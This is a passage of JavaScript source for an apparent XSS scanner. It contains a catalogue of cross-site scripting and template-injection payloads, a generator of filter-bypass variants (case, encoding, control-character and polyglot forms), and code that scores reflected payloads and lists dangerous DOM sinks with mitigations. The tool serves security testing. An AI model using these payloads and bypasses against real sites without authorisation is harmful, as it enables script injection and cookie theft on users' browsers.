    payload: '<iframe srcdoc="<script>alert(1)</script>">',
    category: "embedded-content",
    context: ["html", "html-body"],
    browser: ["all"],
    description: "Iframe srcdoc injection",
    severity: "high",
    bypassTechnique: "none",
    requiresInteraction: false,
    cspBypass: true
  },
  {
    id: "EMB-003",
    payload: '<iframe src="data:text/html,<script>alert(1)</script>">',
    category: "embedded-content",
    context: ["html", "html-body"],
    browser: ["firefox", "chrome"],
    description: "Iframe data URI",
    severity: "high",
    bypassTechnique: "data-uri",
    requiresInteraction: false,
    cspBypass: true
  },
  {
    id: "EMB-004",
    payload: '<embed src="data:text/html,<script>alert(1)</script>">',
    category: "embedded-content",
    context: ["html", "html-body"],
    browser: ["firefox"],
    description: "Embed data URI",
    severity: "high",
    bypassTechnique: "data-uri",
    requiresInteraction: false,
    cspBypass: true
  },
  {
    id: "EMB-005",
    payload: '<object data="data:text/html,<script>alert(1)</script>">',
    category: "embedded-content",
    context: ["html", "html-body"],
    browser: ["firefox"],
    description: "Object data URI",
    severity: "high",
    bypassTechnique: "data-uri",
    requiresInteraction: false,
    cspBypass: true
  },
  {
    id: "EMB-006",
    payload: '<base href="javascript:alert(1)//">',
    category: "embedded-content",
    context: ["html", "html-body"],
    browser: ["all"],
    description: "Base tag hijack",
    severity: "high",
    bypassTechnique: "base-hijack",
    requiresInteraction: true,
    cspBypass: false
  },
  {
    id: "EMB-007",
    payload: '<form action="javascript:alert(1)"><input type=submit>',
    category: "embedded-content",
    context: ["html", "html-body"],
    browser: ["ie", "edge-old"],
    description: "Form action javascript:",
    severity: "medium",
    bypassTechnique: "form-action",
    requiresInteraction: true,
    cspBypass: true
  },
  {
    id: "EMB-008",
    payload: '<button formaction="javascript:alert(1)">click</button>',
    category: "embedded-content",
    context: ["html", "html-body"],
    browser: ["all"],
    description: "Formaction button hijack",
    severity: "medium",
    bypassTechnique: "form-action",
    requiresInteraction: true,
    cspBypass: true
  },
  {
    id: "EMB-009",
    payload: '<isindex action="javascript:alert(1)" type=image>',
    category: "embedded-content",
    context: ["html", "html-body"],
    browser: ["ie"],
    description: "Isindex deprecated tag",
    severity: "medium",
    bypassTechnique: "deprecated-tag",
    requiresInteraction: true,
    cspBypass: true
  },
  {
    id: "EMB-010",
    payload: '<frame src="javascript:alert(1)">',
    category: "embedded-content",
    context: ["html", "html-body"],
    browser: ["ie", "edge-old"],
    description: "Frame tag javascript:",
    severity: "high",
    bypassTechnique: "deprecated-tag",
    requiresInteraction: false,
    cspBypass: true
  },
  {
    id: "TMP-001",
    payload: '{{constructor.constructor("alert(1)")()}}',
    category: "template",
    context: ["angular", "template"],
    browser: ["all"],
    description: "Angular sandbox escape",
    severity: "critical",
    bypassTechnique: "angular-sandbox",
    requiresInteraction: false,
    cspBypass: false
  },
  {
    id: "TMP-002",
    payload: "${alert(1)}",
    category: "template",
    context: ["template", "es6-template"],
    browser: ["all"],
    description: "Template literal expression",
    severity: "critical",
    bypassTechnique: "template-literal",
    requiresInteraction: false,
    cspBypass: false
  },
  {
    id: "TMP-003",
    payload: "#{alert(1)}",
    category: "template",
    context: ["ruby-template", "vue"],
    browser: ["all"],
    description: "Ruby/Vue template expression",
    severity: "critical",
    bypassTechnique: "template-expression",
    requiresInteraction: false,
    cspBypass: false
  },
  {
    id: "TMP-004",
    payload: '{{_constructor.constructor("alert(1)")()}}',
    category: "template",
    context: ["angular"],
    browser: ["all"],
    description: "Angular underscore constructor",
    severity: "critical",
    bypassTechnique: "angular-sandbox",
    requiresInteraction: false,
    cspBypass: false
  },
  {
    id: "TMP-005",
    payload: '{{"".sub.constructor("alert(1)")()}}',
    category: "template",
    context: ["angular"],
    browser: ["all"],
    description: "Angular string sub constructor",
    severity: "critical",
    bypassTechnique: "angular-sandbox",
    requiresInteraction: false,
    cspBypass: false
  },
  {
    id: "TMP-006",
    payload: '<%= System.exec("calc") %>',
    category: "template",
    context: ["erb", "ruby-template"],
    browser: ["server-side"],
    description: "ERB template injection (RCE)",
    severity: "critical",
    bypassTechnique: "erb-injection",
    requiresInteraction: false,
    cspBypass: false
  },
  {
    id: "TMP-007",
    payload: "${7*7}",
    category: "template",
    context: ["freemarker", "velocity", "thymeleaf"],
    browser: ["server-side"],
    description: "Math expression template test",
    severity: "info",
    bypassTechnique: "template-detection",
    requiresInteraction: false,
    cspBypass: false
  },
  {
    id: "TMP-008",
    payload: "{{7*7}}",
    category: "template",
    context: ["jinja2", "twig", "angular"],
    browser: ["server-side"],
    description: "Double brace math test",
    severity: "info",
    bypassTechnique: "template-detection",
    requiresInteraction: false,
    cspBypass: false
  },
  {
    id: "DOM-001",
    payload: "#<img src=x onerror=alert(1)>",
    category: "dom-based",
    context: ["hash", "fragment"],
    browser: ["all"],
    description: "Hash based DOM XSS (innerHTML sink)",
    severity: "critical",
    bypassTechnique: "dom-source",
    requiresInteraction: false,
    cspBypass: true
  },
  {
    id: "DOM-002",
    payload: "?param=<img src=x onerror=alert(1)>",
    category: "dom-based",
    context: ["search", "querystring"],
    browser: ["all"],
    description: "Query param DOM XSS",
    severity: "critical",
    bypassTechnique: "dom-source",
    requiresInteraction: false,
    cspBypass: true
  },
  {
    id: "DOM-003",
    payload: "javascript:alert(1)#<img src=x onerror=alert(1)>",
    category: "dom-based",
    context: ["location"],
    browser: ["all"],
    description: "Location based DOM XSS",
    severity: "critical",
    bypassTechnique: "dom-source",
    requiresInteraction: false,
    cspBypass: true
  },
  {
    id: "DOM-004",
    payload: "<img src=x onerror=alert(1)>",
    category: "dom-based",
    context: ["inner-html", "outer-html"],
    browser: ["all"],
    description: "innerHTML assignment payload",
    severity: "critical",
    bypassTechnique: "dom-sink",
    requiresInteraction: false,
    cspBypass: true
  },
  {
    id: "DOM-005",
    payload: "'-alert(1)-'",
    category: "dom-based",
    context: ["eval", "setTimeout", "setInterval"],
    browser: ["all"],
    description: "Eval-based DOM XSS",
    severity: "critical",
    bypassTechnique: "dom-sink",
    requiresInteraction: false,
    cspBypass: true
  },
  {
    id: "DOM-006",
    payload: "<script>alert(1)</script>",
    category: "dom-based",
    context: ["document-write", "document-writeln"],
    browser: ["all"],
    description: "Document.write DOM XSS",
    severity: "critical",
    bypassTechnique: "dom-sink",
    requiresInteraction: false,
    cspBypass: true
  },
  {
    id: "DOM-007",
    payload: "<svg onload=alert(1)>",
    category: "dom-based",
    context: ["jquery-html", "jquery-append", "jquery-before", "jquery-after"],
    browser: ["all"],
    description: "jQuery manipulation DOM XSS",
    severity: "critical",
    bypassTechnique: "jquery-sink",
    requiresInteraction: false,
    cspBypass: true
  },
  {
    id: "DOM-008",
    payload: '<a href="data:text/html,<script>alert(1)</script>">click</a>',
    category: "dom-based",
    context: ["jquery-replaceWith", "jquery-prepend"],
    browser: ["all"],
    description: "jQuery replace payload",
    severity: "high",
    bypassTechnique: "jquery-sink",
    requiresInteraction: true,
    cspBypass: true
  },
  {
    id: "DOM-009",
    payload: '"><script>alert(parent.document.cookie)</script>',
    category: "dom-based",
    context: ["postMessage"],
    browser: ["all"],
    description: "postMessage based XSS",
    severity: "critical",
    bypassTechnique: "dom-source",
    requiresInteraction: false,
    cspBypass: true
  },
  {
    id: "DOM-010",
    payload: "<script>alert(1)</script>",
    category: "dom-based",
    context: ["localStorage", "sessionStorage"],
    browser: ["all"],
    description: "Storage-based DOM XSS",
    severity: "high",
    bypassTechnique: "dom-storage",
    requiresInteraction: false,
    cspBypass: true
  }
];
function generateAdditionalPayloads() {
  const additional = [];
  let idCounter = 1000;
  const basePayloads = [
    "<script>alert(1)</script>",
    "<img src=x onerror=alert(1)>",
    "<svg onload=alert(1)>",
    "<body onload=alert(1)>",
    "<input onfocus=alert(1) autofocus>",
    "<marquee onstart=alert(1)>",
    "<video autoplay onerror=alert(1)>",
    "<audio src=x onerror=alert(1)>"
  ];
  const caseVariations = [
    (s) => s.toUpperCase(),
    (s) => s.toLowerCase(),
    (s) => s.split("").map((c, i) => i % 2 === 0 ? c.toLowerCase() : c.toUpperCase()).join(""),
    (s) => s.replace(/script/gi, "ScRiPt").replace(/on/gi, "On")
  ];
  for (const base of basePayloads) {
    for (const variation of caseVariations) {
      if (additional.length < 150) {
        const payload = variation(base);
        additional.push({
          id: `GEN-CASE-${String(idCounter++).padStart(4, "0")}`,
          payload,
          category: "generated",
          context: ["html", "html-body"],
          browser: ["all"],
          description: `Case variation: ${payload.substring(0, 35)}`,
          severity: "critical",
          bypassTechnique: "case-variation",
          requiresInteraction: false,
          cspBypass: false
        });
      }
    }
  }
  const whitespaceChars = ["\t", `
`, "\r", "\f", "\v"];
  for (const base of basePayloads.slice(0, 4)) {
    for (const ws of whitespaceChars) {
      if (additional.length < 250) {
        const payload = base.replace(/ /g, ws);
        additional.push({
          id: `GEN-WS-${String(idCounter++).padStart(4, "0")}`,
          payload,
          category: "generated",
          context: ["html", "html-body"],
          browser: ["all"],
          description: `Whitespace variation`,
          severity: "critical",
          bypassTechnique: "whitespace-injection",
          requiresInteraction: false,
          cspBypass: false
        });
      }
    }
  }
  const encodeFunctions = [
    (s) => s.split("").map((c) => `&#${c.charCodeAt()};`).join(""),
    (s) => s.split("").map((c) => `&#x${c.charCodeAt(0).toString(16)};`).join(""),
    (s) => encodeURIComponent(s),
    (s) => s.replace(/[<>]/g, (c) => `\\x${c.charCodeAt(0).toString(16)}`)
  ];
  for (const base of basePayloads.slice(0, 3)) {
    for (const encoder of encodeFunctions) {
      if (additional.length < 400) {
        const payload = encoder(base);
        additional.push({
          id: `GEN-ENC-${String(idCounter++).padStart(4, "0")}`,
          payload,
          category: "generated",
          context: ["html", "html-body"],
          browser: ["all"],
          description: `Encoded variation`,
          severity: "high",
          bypassTechnique: "encoding-variation",
          requiresInteraction: false,
          cspBypass: false
        });
      }
    }
  }
  const controlChars = ["\x00", "\x01", "\x02", "\x03", "\xFF", "\xFE"];
  for (const base of basePayloads.slice(0, 2)) {
    for (const ctrl of controlChars) {
      if (additional.length < 450) {
        const insertPos = Math.floor(base.length / 2);
        const payload = base.slice(0, insertPos) + ctrl + base.slice(insertPos);
        additional.push({
          id: `GEN-CTRL-${String(idCounter++).padStart(4, "0")}`,
          payload,
          category: "generated",
          context: ["html", "html-body"],
          browser: ["ie", "edge"],
          description: `Control character injection`,
          severity: "critical",
          bypassTechnique: "control-char",
          requiresInteraction: false,
          cspBypass: false
        });
      }
    }
  }
  const bypassKeywords = [
    "script",
    "Script",
    "SCRIPT",
    "script",
    "script",
    "img",
    "Img",
    "IMG",
    "img",
    "img",
    "svg",
    "SVG",
    "Svg",
    "svg",
    "onerror",
    "OnError",
    "ONERROR",
    "onerror",
    "onload",
    "OnLoad",
    "ONLOAD",
    "onload"
  ];
  for (const kw of bypassKeywords.slice(0, 3)) {
    if (additional.length < 600) {
      additional.push({
        id: `GEN-BYP-${String(idCounter++).padStart(4, "0")}`,
        payload: `<${kw}>alert(1)</${kw}>`,
        category: "bypass",
        context: ["html"],
        browser: ["all"],
        description: `Case/space bypass: ${kw}`,
        severity: "critical",
        bypassTechnique: "combined-bypass",
        requiresInteraction: false,
        cspBypass: false
      });
    }
  }
  const dataContents = [
    "<script>alert(1)</script>",
    "<img src=x onerror=alert(1)>",
    "<svg onload=alert(1)>",
    "<body onload=alert(1)>"
  ];
  const dataEncodings = [
    (s) => `data:text/html,${encodeURIComponent(s)}`,
    (s) => `data:text/html;base64,${btoa(s)}`,
    (s) => `data:text/html;charset=utf-8,${encodeURIComponent(s)}`
  ];
  for (const content of dataContents) {
    for (const encoder of dataEncodings) {
      if (additional.length < 700) {
        additional.push({
          id: `GEN-DAT-${String(idCounter++).padStart(4, "0")}`,
          payload: encoder(content),
          category: "data-uri",
          context: ["href", "src"],
          browser: ["all"],
          description: `Data URI: ${content.substring(0, 30)}`,
          severity: "critical",
          bypassTechnique: "data-uri-variation",
          requiresInteraction: true,
          cspBypass: true
        });
      }
    }
  }
  const polyglots = [
    `"'><script>alert(1)</script>`,
    `'"><script>alert(document.cookie)</script>`,
    `'"><img src=x onerror=alert(1)>`,
    `'"><svg/onload=alert(1)>`,
    `'"><body/onload=alert(1)>`,
    `'"><details/open/ontoggle=alert(1)>`,
    `'"><math><mtext><table><mglyph><style><!--</style><img src=x onerror=alert(1)>`,
    `'"><svg><!--<script>alert(1)--></script>`,
    "'-alert(1)-'",
    "\\'-alert(1)-//",
    "</script><script>alert(1)</script>",
    "</title><script>alert(1)</script>",
    "</textarea><script>alert(1)</script>",
    "</style><script>alert(1)</script>",
    "--!><script>alert(1)</script>"
  ];
  for (const pg of polyglots) {
    if (additional.length < 850) {
      additional.push({
        id: `GEN-POL-${String(idCounter++).padStart(4, "0")}`,
        payload: pg,
        category: "polyglot",
        context: ["html", "attribute-value", "script-block"],
        browser: ["all"],
        description: `Polyglot: ${pg.substring(0, 40)}`,
        severity: "critical",
        bypassTechnique: "polyglot-variation",
        requiresInteraction: false,
        cspBypass: false
      });
    }
  }
  const domPatterns = [
    { p: "<img src=1 onerror=alert(1)>", ctx: ["inner-html"] },
    { p: "<svg/onload=alert(1)>", ctx: ["inner-html"] },
    { p: "javascript:alert(1)", ctx: ["location"] },
    { p: "'-alert(1)-'", ctx: ["eval"] },
    { p: "\\\"-alert(1)//", ctx: ["json"] },
    { p: "</script><script>alert(1)</script>", ctx: ["dom-write"] },
    { p: '{{constructor.constructor("alert(1)")()}}', ctx: ["angular"] },
    { p: "${alert(1)}", ctx: ["template"] }
  ];
  for (const dp of domPatterns) {
    if (additional.length < 950) {
      additional.push({
        id: `GEN-DOM-${String(idCounter++).padStart(4, "0")}`,
        payload: dp.p,
        category: "dom-based",
        context: dp.ctx,
        browser: ["all"],
        description: `DOM pattern: ${dp.p.substring(0, 35)}`,
        severity: "high",
        bypassTechnique: "dom-pattern",
        requiresInteraction: false,
        cspBypass: false
      });
    }
  }
  while (additional.length < 1020) {
    const randType = Math.floor(Math.random() * 5);
    let payload = "";
    switch (randType) {
      case 0:
        payload = `<img src=${Math.random().toString(36).substring(7)} onerror=alert(${Math.floor(Math.random() * 100)})>`;
        break;
      case 1:
        payload = `<svg/onload=alert(${Math.floor(Math.random() * 100)})>`;
        break;
      case 2:
        payload = `<script>alert(${Math.floor(Math.random() * 100)})</script>`;
        break;
      case 3:
        payload = `'"><script>alert(${Math.floor(Math.random() * 100)})</script>`;
        break;
      case 4:
        payload = `javascript:alert(${Math.floor(Math.random() * 100)})`;
        break;
    }
    additional.push({
      id: `GEN-RND-${String(idCounter++).padStart(4, "0")}`,
      payload,
      category: "generated",
      context: ["html"],
      browser: ["all"],
      description: "Generated random variation",
      severity: "high",
      bypassTechnique: "random-variation",
      requiresInteraction: payload.includes("javascript:") || payload.includes("onclick"),
      cspBypass: payload.includes("javascript:")
    });
  }
  return additional;
}
var COMPLETE_PAYLOADS = [...XSS_PAYLOADS, ...generateAdditionalPayloads()];

class ContextAnalyzer {
  marker;
  constructor(marker) {
    this.marker = marker;
  }
  analyzeContext(body, originalPayload) {
    const markerIndex = body.indexOf(this.marker);
    if (markerIndex === -1) {
      return this.createDefaultAnalysis();
    }
    const startExtract = Math.max(0, markerIndex - 200);
    const endExtract = Math.min(body.length, markerIndex + this.marker.length + originalPayload.length + 200);
    const surroundingHTML = body.substring(startExtract, endExtract);
    const injectionContext = this.determineInjectionContext(body, markerIndex, originalPayload);
    const tagNesting = this.getTagNesting(body, markerIndex);
    const isExecutablePosition = this.isExecutableContext(injectionContext, body, markerIndex, originalPayload);
    const sanitizationDetected = this.detectSanitization(body, markerIndex, originalPayload);
    return {
      injectionContext,
      surroundingHTML: surroundingHTML.replace(/\s+/g, " ").trim().substring(0, 400),
      tagNesting,
      isExecutablePosition,
      sanitizationDetected
    };
  }
  determineInjectionContext(body, markerIndex, originalPayload) {
    const textBefore = body.substring(Math.max(0, markerIndex - 500), markerIndex);
    const textAfter = body.substring(markerIndex);
    if (this.isInComment(textBefore, textAfter)) {
      return "comment";
    }
    if (this.isInJavaScriptString(textBefore)) {
      return "javascript-string";
    }
    if (this.isInStyleTag(textBefore, textAfter)) {
      return "style";
    }
    if (this.isInScriptBlock(textBefore, textAfter) && !this.isInJavaScriptString(textBefore)) {
      return "script";
    }
    if (this.isInAttributeContext(textBefore, textAfter)) {
      return "html-attribute";
    }
    if (this.isInURLContext(textBefore)) {
      return "url";
    }
    if (this.isInSVGContext(textBefore)) {
      return "svg";
    }
    return "html-body";
  }
  isInComment(textBefore, textAfter) {
    let commentDepth = 0;
    const commentRegex = /<!--|-->/g;
    let match;
    const searchArea = textBefore;
    while ((match = commentRegex.exec(searchArea)) !== null) {
      if (match[0] === "<!--") {
        commentDepth++;
      } else {
        commentDepth--;
      }
    }
    if (commentDepth > 0 || textBefore.endsWith("<!--")) {
      return true;
    }
    const lastOpenComment = textBefore.lastIndexOf("<!--");
    const lastCloseComment = textBefore.lastIndexOf("-->");
    if (lastOpenComment > lastCloseComment) {
      return true;
    }
    return false;
  }
  isInJavaScriptString(textBefore) {
    let inSingleQuote = false;
    let inDoubleQuote = false;
    let inTemplateLiteral = false;
    let inScriptTag = false;
    let escapeNext = false;
    const scriptTagMatch = textBefore.match(/<script[^>]*>/gi);
    const closeScriptTagMatch = textBefore.match(/<\/script\s*>/gi);
    if (scriptTagMatch && (!closeScriptTagMatch || scriptTagMatch.length > closeScriptTagMatch.length)) {
      inScriptTag = true;
    } else {
      return false;
    }
    for (let i = textBefore.length - 1;i >= 0; i--) {
      const char = textBefore[i];
      if (escapeNext) {
        escapeNext = false;
        continue;
      }
      if (char === "\\") {
        escapeNext = true;
        continue;
      }
      if (inTemplateLiteral) {
        if (char === "`")
          inTemplateLiteral = false;
        continue;
      }
      if (inDoubleQuote) {
        if (char === '"')
          inDoubleQuote = false;
        continue;
      }
      if (inSingleQuote) {
        if (char === "'")
          inSingleQuote = false;
        continue;
      }
      if (char === "`") {
        inTemplateLiteral = true;
      } else if (char === '"') {
        inDoubleQuote = true;
      } else if (char === "'") {
        inSingleQuote = true;
      }
    }
    return inSingleQuote || inDoubleQuote || inTemplateLiteral;
  }
  isInStyleTag(textBefore, textAfter) {
    const lastStyleOpen = textBefore.lastIndexOf("<style");
    const lastStyleClose = textBefore.lastIndexOf("</style");
    if (lastStyleOpen > lastStyleClose) {
      const afterStyleOpen = textBefore.substring(lastStyleOpen);
      if (afterStyleOpen.includes(">")) {
        return true;
      }
    }
    return false;
  }
  isInScriptBlock(textBefore, textAfter) {
    const lastScriptOpen = textBefore.lastIndexOf("<script");
    const lastScriptClose = textBefore.lastIndexOf("</script");
    if (lastScriptOpen > lastScriptClose) {
      const afterScriptOpen = textBefore.substring(lastScriptOpen);
      if (afterScriptOpen.includes(">")) {
        return true;
      }
    }
    return false;
  }
  isInAttributeContext(textBefore, textAfter) {
    const attrPattern = /(\w[\w-]*)\s*=\s*["'][^"']*$/;
    const unquotedAttrPattern = /(\w[\w-]*)\s*=\s*[^\s>"']*$/;
    if (attrPattern.test(textBefore.slice(-200))) {
      return true;
    }
    if (unquotedAttrPattern.test(textBefore.slice(-100))) {
      return true;
    }
    const recentText = textBefore.slice(-300);
    const singleQuoteMatches = (recentText.match(/'/g) || []).length;
    const doubleQuoteMatches = (recentText.match(/"/g) || []).length;
    if (singleQuoteMatches % 2 === 1 || doubleQuoteMatches % 2 === 1) {
      if (/=\s*['"]?$/.test(recentText.slice(-50))) {
        return true;
      }
    }
    return false;
  }
  isInURLContext(textBefore) {
    const urlAttributes = ["href=", "src=", "action=", "formaction=", "data=", "xlink:href="];
    const lowerBefore = textBefore.toLowerCase();
    for (const attr of urlAttributes) {
      if (lowerBefore.includes(attr)) {
        const attrIndex = lowerBefore.lastIndexOf(attr);
        const afterAttr = textBefore.substring(attrIndex + attr.length);
        if (/^[\s"'`]*$/.test(afterAttr.slice(-50)) || afterAttr.length < 100) {
          return true;
        }
      }
    }
    return false;
  }
  isInSVGContext(textBefore) {
    const svgOpen = textBefore.lastIndexOf("<svg");
    const svgClose = textBefore.lastIndexOf("</svg");
    return svgOpen > svgClose;
  }
  getTagNesting(body, position) {
    const tags = [];
    const textBefore = body.substring(0, position);
    const openTagRegex = /<([a-zA-Z][a-zA-Z0-9]*)[\s>\/]/g;
    const closeTagRegex = /<\/([a-zA-Z][a-zA-Z0-9]*)[\s>]/g;
    const openTags = [];
    let match;
    while ((match = openTagRegex.exec(textBefore)) !== null) {
      const tagName = match[1].toLowerCase();
      const voidElements = ["area", "base", "br", "col", "embed", "hr", "img", "input", "link", "meta", "param", "source", "track", "wbr"];
      if (!voidElements.includes(tagName)) {
        openTags.push(tagName);
      }
    }
    while ((match = closeTagRegex.exec(textBefore)) !== null) {
      const tagName = match[1].toLowerCase();
      const lastIndex = openTags.lastIndexOf(tagName);
      if (lastIndex !== -1) {
        openTags.splice(lastIndex, 1);
      }
    }
    return openTags.slice(-10);
  }
  isExecutableContext(context, body, markerIndex, originalPayload) {
    switch (context) {
      case "comment":
        return false;
      case "style":
        return originalPayload.includes("</style>") || originalPayload.includes("expression(");
      case "javascript-string":
        return originalPayload.includes("'") || originalPayload.includes('"') || originalPayload.includes("\\") || originalPayload.includes("</script>");
      case "html-attribute":
        return originalPayload.includes('"') || originalPayload.includes("'") || originalPayload.includes(">") || originalPayload.includes("`");
      case "script":
        return this.hasValidJavaScript(originalPayload);
      case "html-body":
      case "svg":
        return originalPayload.includes("<") && (originalPayload.includes("<script") || originalPayload.includes("<img") || originalPayload.includes("<svg") || originalPayload.includes("<body") || originalPayload.includes("<iframe") || /on\w+\s*=/.test(originalPayload));
      case "url":
        return originalPayload.toLowerCase().includes("javascript:") || originalPayload.includes("data:");
      default:
        return false;
    }
  }
  hasValidJavaScript(payload) {
    const jsPatterns = [
      /alert\s*\(/,
      /prompt\s*\(/,
      /confirm\s*\(/,
      /eval\s*\(/,
      /document\.cookie/,
      /window\./,
      /document\./,
      /console\./,
      /new\s+Function/,
      /setTimeout\s*\(/,
      /setInterval\s*\(/,
      /constructor\s*[/[]/
    ];
    return jsPatterns.some((p) => p.test(payload));
  }
  detectSanitization(body, markerIndex, originalPayload) {
    const afterMarker = body.substring(markerIndex + this.marker.length);
    const entityEncoded = afterMarker.includes("&lt;") || afterMarker.includes("&gt;") || afterMarker.includes("&amp;") || afterMarker.includes("&#") && /\d+;/.test(afterMarker.substring(0, 50));
    if (entityEncoded) {
      return {
        detected: true,
        method: "html-entity-encoding",
        evidence: "Payload appears to be HTML entity encoded"
      };
    }
    if (originalPayload.includes("<") && !afterMarker.includes("<")) {
      const strippedPayload = originalPayload.replace(/[<>]/g, "");
      if (afterMarker.includes(strippedPayload.substring(0, 20))) {
        return {
          detected: true,
          method: "tag-stripping",
          evidence: "HTML tags appear to have been removed from payload"
        };
      }
    }
    if (/on\w+\s*=/i.test(originalPayload) && !/on\w+\s*=/i.test(afterMarker.substring(0, 200))) {
      return {
        detected: true,
        method: "event-handler-removal",
        evidence: "Event handlers appear to have been removed from payload"
      };
    }
    const jsKeywords = ["alert", "prompt", "confirm", "eval", "document", "window"];
    const foundKeyword = jsKeywords.find((kw) => originalPayload.toLowerCase().includes(kw) && !afterMarker.toLowerCase().substring(0, 200).includes(kw));
    if (foundKeyword) {
      return {
        detected: true,
        method: "keyword-filtering",
        evidence: `JavaScript keyword "${foundKeyword}" appears to have been filtered`
      };
    }
    if (/%[0-9a-f]{2}/i.test(afterMarker.substring(0, 100)) && !/%[0-9a-f]{2}/i.test(originalPayload)) {
      return {
        detected: true,
        method: "url-encoding",
        evidence: "Payload appears to have been URL encoded by server"
      };
    }
    if (afterMarker.includes("\x00")) {
      return {
        detected: true,
        method: "null-byte-insertion",
        evidence: "Null bytes detected in output (possible WAF interference)"
      };
    }
    const quoteEscaped = afterMarker.includes("\\\"") || afterMarker.includes("\\'") || afterMarker.includes("\\\\");
    if (quoteEscaped && (originalPayload.includes('"') || originalPayload.includes("'"))) {
      return {
        detected: true,
        method: "quote-escaping",
        evidence: "Quotes appear to have been escaped"
      };
    }
    return {
      detected: false
    };
  }
  createDefaultAnalysis() {
    return {
      injectionContext: "unknown",
      surroundingHTML: "",
      tagNesting: [],
      isExecutablePosition: false,
      sanitizationDetected: {
        detected: false
      }
    };
  }
}

class ConfidenceScorer {
  calculateConfidence(contextAnalysis, originalPayload, reflectionFound, domSinkFound, domDetails) {
    const reasons = [];
    let positiveIndicators = 0;
    let negativeIndicators = 0;
    if (!reflectionFound) {
      return {
        level: "FALSE_POSITIVE",
        reasons: ["Payload not reflected in response"],
        numericScore: 0
      };
    }
    if (contextAnalysis.injectionContext === "comment") {
      negativeIndicators += 10;
      reasons.push("Payload is inside HTML comment (not executable)");
    }
    if (contextAnalysis.sanitizationDetected.detected) {
      const method = contextAnalysis.sanitizationDetected.method;
      negativeIndicators += 3;
      reasons.push(`Sanitization detected: ${method}`);
      if (method === "tag-stripping" || method === "keyword-filtering") {
        negativeIndicators += 3;
      }
    }
    if (contextAnalysis.isExecutablePosition) {
      positiveIndicators += 4;
      reasons.push("Payload is in executable position");
    }
    if (contextAnalysis.injectionContext === "html-body") {
      positiveIndicators += 2;
      reasons.push("Injected directly into HTML body");
    }
    if (contextAnalysis.injectionContext === "script") {
      positiveIndicators += 3;
      reasons.push("Injected into script block context");
    }
    if (this.hasDangerousPattern(originalPayload)) {
      positiveIndicators += 2;
      reasons.push("Payload contains known dangerous pattern");
    }
    if (this.isAutoExecuting(originalPayload)) {
      positiveIndicators += 2;
      reasons.push("Payload auto-executes (no user interaction required)");
    }
    if (this.properlyBreaksContext(originalPayload, contextAnalysis.injectionContext)) {
      positiveIndicators += 2;
      reasons.push("Payload properly breaks out of current context");
    }
    if (domSinkFound) {
      positiveIndicators += 3;
      reasons.push("DOM XSS sink identified in page source");
      if (domDetails?.sourcePattern) {
        positiveIndicators += 1;
        reasons.push(`DOM XSS source identified: ${domDetails.sourcePattern}`);
      }
      if (domDetails?.jqueryVulnerable) {
        positiveIndicators += 1;
        reasons.push("jQuery-specific vulnerability pattern detected");
      }
    }
    const netScore = positiveIndicators - negativeIndicators;
    if (netScore >= 6) {
      return {
        level: "CONFIRMED_EXECUTABLE",
        reasons,
        numericScore: Math.min(0.95, 0.7 + netScore * 0.04)
      };
    } else if (netScore >= 3) {
      return {
        level: "LIKELY_EXECUTABLE",
        reasons,
        numericScore: 0.55 + netScore * 0.05
      };
    } else if (netScore >= 0 && !contextAnalysis.sanitizationDetected.detected) {
      return {
        level: "POSSIBLY_EXECUTABLE",
        reasons,
        numericScore: 0.3 + positiveIndicators * 0.05
      };
    } else if (contextAnalysis.sanitizationDetected.detected) {
      return {
        level: "SANITIZED_DETECTED",
        reasons,
        numericScore: 0.15
      };
    } else if (negativeIndicators >= 5) {
      return {
        level: "NOT_EXECUTABLE",
        reasons,
        numericScore: 0.05
      };
    } else {
      return {
        level: "FALSE_POSITIVE",
        reasons: reasons.length > 0 ? reasons : ["Insufficient indicators of exploitability"],
        numericScore: 0.02
      };
    }
  }
  hasDangerousPattern(payload) {
    const dangerousPatterns = [
      /<script[^>]*>/i,
      /on\w+\s*=\s*(alert|prompt|confirm|eval)/i,
      /javascript\s*:/i,
      /data\s*:\s*text\/html/i,
      /<svg[^>]*on/i,
      /<img[^>]*onerror/i,
      /<body[^>]*on/i,
      /expression\s*\(/i,
      /vbscript\s*:/i
    ];
    return dangerousPatterns.some((p) => p.test(payload));
  }
  isAutoExecuting(payload) {
    const autoEvents = [
      "onload",
      "onerror",
      "ontoggle",
      "onanimationstart",
      "onanimationend",
      "ontransitionend",
      "onfocus",
      "onstart",
      "onbegin",
      "onmessage"
    ];
    const lowerPayload = payload.toLowerCase();
    return autoEvents.some((event) => lowerPayload.includes(event));
  }
  properlyBreaksContext(payload, context) {
    switch (context) {
      case "html-attribute":
        return payload.includes('"') || payload.includes("'") || payload.includes(">");
      case "javascript-string":
        return payload.includes("'") || payload.includes('"') || payload.includes("</script>");
      case "style":
        return payload.includes("</style>") || payload.includes("</");
      case "comment":
        return payload.includes("-->") || payload.includes("--!>");
      default:
        return true;
    }
  }
}

class DomXssDetector {
  static DANGEROUS_SINKS = [
    {
      pattern: ".innerHTML",
      type: "dom",
      description: "innerHTML assignment - parses HTML",
      severity: "critical",
      sources: ["location.hash", "location.search", "postMessage.data", "localStorage", "sessionStorage", "name property"],
      mitigation: "Use textContent instead of innerHTML, or sanitize input with DOMPurify"
    },
    {
      pattern: ".outerHTML",
      type: "dom",
      description: "outerHTML assignment - replaces element including self",
      severity: "critical",
      sources: ["location.hash", "location.search", "postMessage.data"],
      mitigation: "Use safe DOM manipulation methods"
    },
    {
      pattern: "document.write(",
      type: "dom",
      description: "document.write() - writes HTML to document",
      severity: "critical",
      sources: ["location.hash", "location.search", "document.referrer", "document.domain"],
      mitigation: "Avoid document.write, use DOM APIs instead"
    },
    {
      pattern: "document.writeln(",
      type: "dom",
      description: "document.writeln() - writes HTML with newline",
      severity: "critical",
      sources: ["location.hash", "location.search"],
      mitigation: "Avoid document.writeln, use DOM APIs instead"
    },
    {
      pattern: "eval(",
      type: "dom",
      description: "eval() - executes arbitrary code",
      severity: "critical",
      sources: ["location.hash", "location.search", "postMessage.data", "cookie data"],
      mitigation: "Never use eval() with user input, use JSON.parse() instead"
    },
    {
      pattern: "setTimeout(",
      type: "dom",
      description: "setTimeout with string argument - evaluates as code",
      severity: "high",
      sources: ["location.hash", "user input"],
      mitigation: "Pass function reference instead of string to setTimeout"
    },
    {
      pattern: "setInterval(",
      type: "dom",
      description: "setInterval with string argument - evaluates as code",
      severity: "high",
      sources: ["location.hash", "user input"],
      mitigation: "Pass function reference instead of string to setInterval"
    },
    {
      pattern: "Function(",
      type: "dom",
      description: "Function constructor - creates executable function",
      severity: "critical",
      sources: ["any user input"],
      mitigation: "Never create Function from user input"
    },
    {
